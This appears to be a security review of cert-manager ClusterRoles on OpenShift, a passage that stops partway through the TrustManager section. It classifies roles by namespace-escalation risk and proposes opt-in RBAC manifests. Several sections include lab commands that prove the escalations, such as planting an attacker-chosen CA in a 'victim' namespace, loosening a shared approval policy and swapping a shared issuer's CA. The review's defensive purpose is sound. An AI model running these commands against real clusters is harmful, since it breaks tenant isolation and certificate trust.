# Cert-manager static ClusterRole security review

Review date: 2026-12-15. Scope: **39 existing ClusterRoles, 13 CRDs**. No live cluster was supplied or modified. Commands below are review/lab reproductions, not claims of executed exploits. Replace example names, identities, endpoints and credentials with isolated test fixtures.

## Classification and binding model

- **Safe**: the reviewed role preserves namespace containment under the standard-install baseline. Aggregate readers to `admin`, `edit`, and `view`; aggregate safe writers only to the corresponding write-capable roles. Issuer write safety is scoped to the documented default credential restrictions, described below.
- **Escalating**: a demonstrated capability can cross the namespace boundary, or the role explicitly grants access to cluster-scoped content when effectively bound. Do not aggregate; delegation must be explicit. This includes cluster-scoped read access because the requested boundary includes *seeing* cluster-scoped content.
- **IndeterminantEscalating**: the available implementation/configuration evidence does not establish namespace containment. Do not aggregate.

A namespaced RoleBinding to a ClusterRole **never grants access to cluster-scoped objects**. The cluster-scoped entries below are therefore inert with only a namespace RoleBinding; their classification describes their effective ClusterRoleBinding grants, not a Kubernetes RBAC bypass. Conversely, a namespace RoleBinding to an escalating namespaced API can be sufficient for a controller-mediated escape. A ClusterRoleBinding to even a Safe namespaced reader deliberately grants reads in every namespace and is outside the namespace-containment claim.

The custom label `security.openshift.io/namespace-escalation` records the decision; Kubernetes does not enforce it. Only Safe manifests have aggregation labels. Existing names and rules are preserved. The `admin` files use `verbs: ["*"]`; that wildcard applies only to their named resources, **not** `*/status`, Secrets, RBAC, or the cert-manager `signers` resource. The original `edit` files have no read verbs. Read access used to inspect results below comes from the Safe view grant or a separate observer. No reproduction assumes a write role can modify `/status`.

Opt-in examples use explicit CRUD/read verbs, no aggregation, no wildcard, and no status/signers permissions. They cover both original writer roles without preserving unnecessary wildcard/custom verbs. Bind only the selected example. Creating a ClusterRole alone grants nobody access. Cleanup of a grant uses `oc delete rolebinding NAME -n tenant-a` or `oc delete clusterrolebinding NAME`; deleting a binding does not undo controller-created resources or revoke already issued certificates.

## Source baseline

The operator default branch was resolved to `debef98839493be8db4ed953ad64bdac39f539c8`. [Pinned operand versions](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/Makefile) and [default operand images](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/config/manager/manager.yaml) select cert-manager **v1.21.3**, istio-csr **v0.19.1**, trust-manager **v0.26.0**, and approver-policy **v0.29.0**. [Operator Go dependencies](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/go.mod) also include approver-policy v0.27.0 and an OpenShift cert-manager module replacement; those compile-time dependencies are not the deployed approver image version. The upstream image sources were examined, and the relevant ACME controller/solver files also matched the OpenShift v1.21.3 fork. A deployed image override or digest requires a fresh review.

The authoritative scope/schema inventory is [the bundled CRDs](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests). Operator controllers are under [pkg/controller](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller). Operand implementations: [cert-manager](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller), [istio-csr](https://github.com/cert-manager/istio-csr/blob/v0.19.1/pkg), [trust-manager](https://github.com/cert-manager/trust-manager/blob/v0.26.0/pkg/bundle), [approver-policy](https://github.com/cert-manager/approver-policy/blob/v0.29.0/pkg/internal/approver). Optional operands must be enabled and running for their controller effects to occur.


## Standard-install Issuer mitigations and approval policy

The user requested a check against online best practices. **The identified namespaced Issuer credential concern is mitigated in standard installations.** This is a namespace-boundary decision, not a guarantee that every administrator-supplied external credential is least privilege.

| Concern | Standard-install boundary | Change that invalidates the boundary |
|---|---|---|
| Borrow controller/cloud credentials | `issuerAmbientCredentials` defaults to false. A tenant cannot enable it by setting fields on an Issuer. | A cluster-admin enables `--issuer-ambient-credentials` or an equivalent controller configuration override. |
| Read another namespace's Secret | Issuer Secret selectors resolve in the Issuer namespace; they have no arbitrary Kubernetes namespace override. | Use of a ClusterIssuer, which is reviewed separately, or a nonstandard controller/solver. |
| Mint privileged service-account tokens for Vault | Token creation needs additional controller RBAC; standard installation does not grant arbitrary `serviceaccounts/token` creation. | Additional Role/RoleBinding granting token requests for an identity with cross-namespace authority. |
| Acquire globally trusted signing authority | Installation itself does not populate a tenant namespace with a Kubernetes client CA key or broad external issuer credentials. | An administrator puts such authority in the namespace, configures external trust, or supplies overly broad Vault/cloud/CA policies. |

The [Route53 guidance](https://cert-manager.io/docs/configuration/acme/dns01/route53/#ambient-credentials) explicitly describes the namespaced-Issuer ambient default as a tenant protection and discourages enabling it. [Vault guidance](https://cert-manager.io/docs/configuration/vault/) requires an extra token-request grant and demonstrates limiting it to a named service account, with separate Vault roles and identity restrictions. Source verification agrees: [controller defaults](https://github.com/cert-manager/cert-manager/blob/v1.21.3/internal/apis/config/controller/v1alpha1/defaults.go), [reference resolution](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/helper.go), and the reviewed operator deployment/RBAC assets do not enable Issuer ambient credentials or grant arbitrary token requests.

The [2026 hardening guide](https://cert-manager.io/docs/announcements/controlplane-2026-cert-manager-hardening-guide.pdf#page=72) favors namespace-local Issuers for tenant isolation while recommending restricted issuer-management access and least-privilege credentials. The [installation best-practice guide](https://cert-manager.io/docs/installation/best-practice/) cautions that defaults prioritize compatibility and recommends restricted network access. Thus Safe here covers the reviewed default namespace/credential behavior; it does not claim maximum security for all external deployments. Namespace admin/edit already permit access to local Secrets and workloads; this Issuer grant does not newly make local privileged credentials available to those users. Do not use the standalone writer role as a promise of Secret confidentiality *within* its namespace.

`approver-policy` is an optional controller that evaluates CertificateRequests against cluster-scoped CertificateRequestPolicy objects. Policies can restrict names, usages, CA issuance, lifetime and key properties; RBAC `use` and selectors determine applicability. When Certificate creates the request, the requester is cert-manager's service account, so bind policy use for that identity with appropriate namespace restrictions. [Policy documentation](https://cert-manager.io/docs/policy/approval/approver-policy/)

The builtin auto-approver must be disabled for approver-policy to enforce those restrictions; otherwise the controllers can race. Approver-policy is not a default assumption in this review and does not control Issuer authentication/setup or direct Order/Challenge access. [Installation requirement](https://cert-manager.io/docs/policy/approval/approver-policy/installation/)

**Creation is opt-in:** the operator does not create `ApproverPolicyManager/cluster`. Its reconciler returns without creating it when the object is missing. Moreover, the `ApproverPolicyManager` controller feature gate defaults to false (TechPreview) in this revision. An administrator must enable the feature and create the singleton; controller enablement alone does not create it. [Reconciler](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/approverpolicy/controller.go), [feature defaults](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/api/operator/v1alpha1/features.go).

**OpenShift operator automation:** in the reviewed revision, the operator performs this handoff automatically when `ApproverPolicyManager/cluster` reports Ready for its current generation. With `CertManager/cluster` in Managed state, it persists disable intent, removes builtin approval RBAC, and changes the controller selection to exclude `certificaterequests-approver`. It reports `CertManager.status.autoApproverDisabled: true` only after rollout completes and no old approver-enabled Pods remain. Once requested, disabling stays latched through readiness failures and finalization until ApproverPolicyManager deletion completes; then the operator restores builtin approval (subject to explicit controller-selection overrides). A standard installation without that manager retains the builtin approver. Merely installing policy CRDs, or creating a manager that never becomes Ready, does not establish a completed handoff. [Operator implementation](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/certmanager/cert_manager_autoapprover.go)

```sh
oc get approverpolicymanagers.operator.openshift.io cluster -o yaml
oc get certmanagers.operator.openshift.io cluster -o jsonpath='{.status.autoApproverDisabled}{"\n"}{.status.conditions}{"\n"}'
```

Consequently, the Certificate/CertificateRequest examples requiring permissive automatic approval must not be assumed to work after the operator has handed approval to a restrictive approver-policy deployment. Direct Order/Challenge paths remain separate.


## Complete role inventory

Each cell links the actual ClusterRole YAML, which is the proposed aggregation/status change.

| CRD | Scope | admin | edit | view |
|---|---|---|---|---|

| `approverpolicymanagers.operator.openshift.io` | Cluster | [Escalating](approverpolicymanagers.operator.openshift.io/approverpolicymanagers.operator.openshift.io-v1alpha1-admin.yaml) | [Escalating](approverpolicymanagers.operator.openshift.io/approverpolicymanagers.operator.openshift.io-v1alpha1-edit.yaml) | [Escalating](approverpolicymanagers.operator.openshift.io/approverpolicymanagers.operator.openshift.io-v1alpha1-view.yaml) |

| `bundles.trust.cert-manager.io` | Cluster | [Escalating](bundles.trust.cert-manager.io/bundles.trust.cert-manager.io-v1alpha1-admin.yaml) | [Escalating](bundles.trust.cert-manager.io/bundles.trust.cert-manager.io-v1alpha1-edit.yaml) | [Escalating](bundles.trust.cert-manager.io/bundles.trust.cert-manager.io-v1alpha1-view.yaml) |

| `certificaterequestpolicies.policy.cert-manager.io` | Cluster | [Escalating](certificaterequestpolicies.policy.cert-manager.io/certificaterequestpolicies.policy.cert-manager.io-v1alpha1-admin.yaml) | [Escalating](certificaterequestpolicies.policy.cert-manager.io/certificaterequestpolicies.policy.cert-manager.io-v1alpha1-edit.yaml) | [Escalating](certificaterequestpolicies.policy.cert-manager.io/certificaterequestpolicies.policy.cert-manager.io-v1alpha1-view.yaml) |

| `certificaterequests.cert-manager.io` | Namespaced | [Escalating](certificaterequests.cert-manager.io/certificaterequests.cert-manager.io-v1-admin.yaml) | [Escalating](certificaterequests.cert-manager.io/certificaterequests.cert-manager.io-v1-edit.yaml) | [Safe](certificaterequests.cert-manager.io/certificaterequests.cert-manager.io-v1-view.yaml) |

| `certificates.cert-manager.io` | Namespaced | [Escalating](certificates.cert-manager.io/certificates.cert-manager.io-v1-admin.yaml) | [Escalating](certificates.cert-manager.io/certificates.cert-manager.io-v1-edit.yaml) | [Safe](certificates.cert-manager.io/certificates.cert-manager.io-v1-view.yaml) |

| `certmanagers.operator.openshift.io` | Cluster | [Escalating](certmanagers.operator.openshift.io/certmanagers.operator.openshift.io-v1alpha1-admin.yaml) | [Escalating](certmanagers.operator.openshift.io/certmanagers.operator.openshift.io-v1alpha1-edit.yaml) | [Escalating](certmanagers.operator.openshift.io/certmanagers.operator.openshift.io-v1alpha1-view.yaml) |

| `challenges.acme.cert-manager.io` | Namespaced | [Escalating](challenges.acme.cert-manager.io/challenges.acme.cert-manager.io-v1-admin.yaml) | [Escalating](challenges.acme.cert-manager.io/challenges.acme.cert-manager.io-v1-edit.yaml) | [Safe](challenges.acme.cert-manager.io/challenges.acme.cert-manager.io-v1-view.yaml) |

| `clusterissuers.cert-manager.io` | Cluster | [Escalating](clusterissuers.cert-manager.io/clusterissuers.cert-manager.io-v1-admin.yaml) | [Escalating](clusterissuers.cert-manager.io/clusterissuers.cert-manager.io-v1-edit.yaml) | [Escalating](clusterissuers.cert-manager.io/clusterissuers.cert-manager.io-v1-view.yaml) |

| `http01proxies.operator.openshift.io` | Cluster | [Escalating](http01proxies.operator.openshift.io/http01proxies.operator.openshift.io-v1alpha1-admin.yaml) | [Escalating](http01proxies.operator.openshift.io/http01proxies.operator.openshift.io-v1alpha1-edit.yaml) | [Escalating](http01proxies.operator.openshift.io/http01proxies.operator.openshift.io-v1alpha1-view.yaml) |

| `issuers.cert-manager.io` | Namespaced | [Safe](issuers.cert-manager.io/issuers.cert-manager.io-v1-admin.yaml) | [Safe](issuers.cert-manager.io/issuers.cert-manager.io-v1-edit.yaml) | [Safe](issuers.cert-manager.io/issuers.cert-manager.io-v1-view.yaml) |

| `istiocsrs.operator.openshift.io` | Namespaced | [Escalating](istiocsrs.operator.openshift.io/istiocsrs.operator.openshift.io-v1alpha1-admin.yaml) | [Escalating](istiocsrs.operator.openshift.io/istiocsrs.operator.openshift.io-v1alpha1-edit.yaml) | [Safe](istiocsrs.operator.openshift.io/istiocsrs.operator.openshift.io-v1alpha1-view.yaml) |

| `orders.acme.cert-manager.io` | Namespaced | [Escalating](orders.acme.cert-manager.io/orders.acme.cert-manager.io-v1-admin.yaml) | [Escalating](orders.acme.cert-manager.io/orders.acme.cert-manager.io-v1-edit.yaml) | [Safe](orders.acme.cert-manager.io/orders.acme.cert-manager.io-v1-view.yaml) |

| `trustmanagers.operator.openshift.io` | Cluster | [Escalating](trustmanagers.operator.openshift.io/trustmanagers.operator.openshift.io-v1alpha1-admin.yaml) | [Escalating](trustmanagers.operator.openshift.io/trustmanagers.operator.openshift.io-v1alpha1-edit.yaml) | [Escalating](trustmanagers.operator.openshift.io/trustmanagers.operator.openshift.io-v1alpha1-view.yaml) |


**Totals:** 31 Escalating, 0 IndeterminantEscalating, 8 Safe.

## Escalating


### ApproverPolicyManager (`approverpolicymanagers.operator.openshift.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

`spec.approverPolicyConfig.approveSignerNames` changes which signers the approval service can approve; `controllerConfig` changes its deployment. This affects CertificateRequests across namespaces. Signer permission alone does not bypass CertificateRequestPolicy selection and requester `use` authorization.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get approverpolicymanagers.operator.openshift.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
oc annotate approverpolicymanagers.operator.openshift.io cluster security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
oc patch approverpolicymanagers.operator.openshift.io cluster --type=merge -p '{"spec":{"approverPolicyConfig":{"approveSignerNames":["issuers.cert-manager.io/*","clusterissuers.cert-manager.io/*"]}}}'
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/operator.openshift.io_approverpolicymanagers.yaml), [operator reconciliation](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/approverpolicy).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-approverpolicymanagers-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - approverpolicymanagers
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-approverpolicymanagers-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-approverpolicymanagers-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-approverpolicymanagers-manage --clusterrole=cert-manager-opt-in-approverpolicymanagers-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-approverpolicymanagers-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - approverpolicymanagers
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-approverpolicymanagers-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-approverpolicymanagers-view.yaml
oc create clusterrolebinding cert-manager-opt-in-approverpolicymanagers-view --clusterrole=cert-manager-opt-in-approverpolicymanagers-view --user=alice
```


### Bundle (`bundles.trust.cert-manager.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

`spec.sources` reads trust material from the configured trust namespace or inline PEM. `spec.target.namespaceSelector` selects output namespaces; an empty selector ordinarily targets all permitted namespaces. Targets are named after the Bundle. This can disclose selected certificate material from a different namespace and install attacker-selected trust anchors in other namespaces. Sources are parsed as certificates: this is not arbitrary Secret-byte exfiltration. Secret targets require explicit enablement/authorization, and operator `targetNamespaces` can constrain distribution.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get bundles.trust.cert-manager.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
oc annotate bundles.trust.cert-manager.io boundary-proof security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
# Choose a new Bundle name to avoid changing an existing trust store.
# lab-ca.pem is a valid PEM CA certificate controlled by the test user.
python3 - <<'PYCODE' | oc create -f -
import json
print(json.dumps({"apiVersion":"trust.cert-manager.io/v1alpha1","kind":"Bundle","metadata":{"name":"boundary-proof"},"spec":{"sources":[{"inLine":open("lab-ca.pem").read()}],"target":{"configMap":{"key":"ca.crt"},"namespaceSelector":{"matchLabels":{"kubernetes.io/metadata.name":"victim"}}}}}))
PYCODE
# Cluster-admin observer:
oc -n victim get configmap boundary-proof -o yaml
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/trust.cert-manager.io_bundles.yaml), [target reconciliation](https://github.com/cert-manager/trust-manager/blob/v0.26.0/pkg/bundle/bundle.go).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-bundles-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - trust.cert-manager.io
  resources:
  - bundles
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-bundles-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-bundles-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-bundles-manage --clusterrole=cert-manager-opt-in-bundles-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-bundles-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - trust.cert-manager.io
  resources:
  - bundles
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-bundles-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-bundles-view.yaml
oc create clusterrolebinding cert-manager-opt-in-bundles-view --clusterrole=cert-manager-opt-in-bundles-view --user=alice
```


### CertificateRequestPolicy (`certificaterequestpolicies.policy.cert-manager.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

`spec.allowed`, `constraints`, `selector`, and `plugins` govern approval for matching requests in multiple namespaces. Modifying an already bound policy can relax certificate identity restrictions for its consumers. Creating a permissive policy alone does not grant requesters permission to use it: approver-policy checks `use` using the request identity and namespace. The original admin wildcard additionally includes the custom `use` verb; the recommended management role intentionally omits it.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get certificaterequestpolicies.policy.cert-manager.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
oc annotate certificaterequestpolicies.policy.cert-manager.io shared-policy security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
# shared-policy is an existing policy already bound to requesters with `use`.
oc patch certificaterequestpolicies.policy.cert-manager.io shared-policy --type=merge -p '{"spec":{"allowed":{"dnsNames":{"values":["*"]}}}}'
# Requests matching its selector still need all other policy constraints to pass.
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/policy.cert-manager.io_certificaterequestpolicies.yaml), [selection and use checks](https://github.com/cert-manager/approver-policy/blob/v0.29.0/pkg/internal/approver/manager/predicate/predicate.go).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-certificaterequestpolicies-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - policy.cert-manager.io
  resources:
  - certificaterequestpolicies
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-certificaterequestpolicies-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-certificaterequestpolicies-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-certificaterequestpolicies-manage --clusterrole=cert-manager-opt-in-certificaterequestpolicies-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-certificaterequestpolicies-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - policy.cert-manager.io
  resources:
  - certificaterequestpolicies
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-certificaterequestpolicies-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-certificaterequestpolicies-view.yaml
oc create clusterrolebinding cert-manager-opt-in-certificaterequestpolicies-view --clusterrole=cert-manager-opt-in-certificaterequestpolicies-view --user=alice
```


### CertManager (`certmanagers.operator.openshift.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

`controllerConfig`, `webhookConfig`, `cainjectorConfig`, management state, network policies and unsupported overrides control privileged deployments in `cert-manager`. Controller flags can change global signer/approval behavior and credential use. Environment overrides may reference Secrets in the operand namespace. Merely changing a permitted deployment setting crosses the namespace boundary; arbitrary command execution is not assumed.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get certmanagers.operator.openshift.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
oc annotate certmanagers.operator.openshift.io cluster security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
oc patch certmanagers.operator.openshift.io cluster --type=merge -p '{"spec":{"controllerConfig":{"overrideReplicas":2}}}'
# Cluster-admin observer:
oc -n cert-manager get deployment cert-manager -o jsonpath='{.spec.replicas}{"\n"}'
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/operator.openshift.io_certmanagers.yaml), [deployment controllers](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/operator).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-certmanagers-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - certmanagers
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-certmanagers-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-certmanagers-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-certmanagers-manage --clusterrole=cert-manager-opt-in-certmanagers-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-certmanagers-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - certmanagers
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-certmanagers-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-certmanagers-view.yaml
oc create clusterrolebinding cert-manager-opt-in-certmanagers-view --clusterrole=cert-manager-opt-in-certmanagers-view --user=alice
```


### ClusterIssuer (`clusterissuers.cert-manager.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

`spec.ca`, `acme`, `vault`, `venafi`, and `selfSigned` select shared signing infrastructure. Secret references resolve in the controller cluster-resource namespace, rather than the caller namespace. Changing a shared issuer changes issuance for consumers in all namespaces. Configurable external endpoints combined with these secret references also warrant credential-disclosure review. A CA key is not directly returned by a get of the ClusterIssuer.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get clusterissuers.cert-manager.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
oc annotate clusterissuers.cert-manager.io shared-ca security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
# shared-ca is a lab ClusterIssuer; alternate-ca is a valid CA Secret in
# the configured cluster-resource namespace, provisioned by the lab admin.
oc patch clusterissuers.cert-manager.io shared-ca --type=merge -p '{"spec":{"ca":{"secretName":"alternate-ca"}}}'
# New certificates referencing shared-ca now use the replacement CA.
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_clusterissuers.yaml), [resource namespace selection](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/helper.go).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-clusterissuers-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - cert-manager.io
  resources:
  - clusterissuers
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-clusterissuers-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-clusterissuers-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-clusterissuers-manage --clusterrole=cert-manager-opt-in-clusterissuers-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-clusterissuers-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - cert-manager.io
  resources:
  - clusterissuers
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-clusterissuers-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-clusterissuers-view.yaml
oc create clusterrolebinding cert-manager-opt-in-clusterissuers-view --clusterrole=cert-manager-opt-in-clusterissuers-view --user=alice
```


### HTTP01Proxy (`http01proxies.operator.openshift.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

Even though `spec` is empty, presence/deletion of the singleton controls the MachineConfig `98-nftables-crtmgr-http01-dnat`, which configures nftables DNAT/SNAT on control-plane nodes. The controller checks supported infrastructure and VIP configuration. This is not arbitrary MachineConfig content injection.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get http01proxies.operator.openshift.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
oc annotate http01proxies.operator.openshift.io cluster security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
# Requires a supported BareMetal lab with the feature/controller enabled.
oc create -f - <<'YAML'
apiVersion: operator.openshift.io/v1alpha1
kind: HTTP01Proxy
metadata:
  name: cluster
spec: {}
YAML
# Cluster-admin observer:
oc get machineconfig 98-nftables-crtmgr-http01-dnat -o yaml
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/operator.openshift.io_http01proxies.yaml), [operator reconciliation](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/http01proxy).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-http01proxies-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - http01proxies
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-http01proxies-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-http01proxies-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-http01proxies-manage --clusterrole=cert-manager-opt-in-http01proxies-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-http01proxies-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - http01proxies
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-http01proxies-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-http01proxies-view.yaml
oc create clusterrolebinding cert-manager-opt-in-http01proxies-view --clusterrole=cert-manager-opt-in-http01proxies-view --user=alice
```


### TrustManager (`trustmanagers.operator.openshift.io`)

**admin: Escalating; edit: Escalating; view: Escalating. Scope: Cluster.**

`trustManagerConfig.trustNamespace`, `targetNamespaces`, and `secretTargets` control reads, target writes and generated RBAC. `controllerConfig` changes the privileged deployment and webhook TLS/approval configuration. Removing a target restriction can make existing Bundles write into additional namespaces; Secret target settings can authorize cross-namespace Secret writes. The trust namespace has immutability constraints, so do not assume it can be patched arbitrarily.


The view path is direct cluster-content disclosure after a ClusterRoleBinding. The write path is direct cluster-object mutation, with the additional controller effects described above. Neither path works through a namespace RoleBinding alone.


```sh
oc get trustmanagers.operator.openshift.io -o yaml
# With a writer grant and an existing object, a minimal direct write proof:
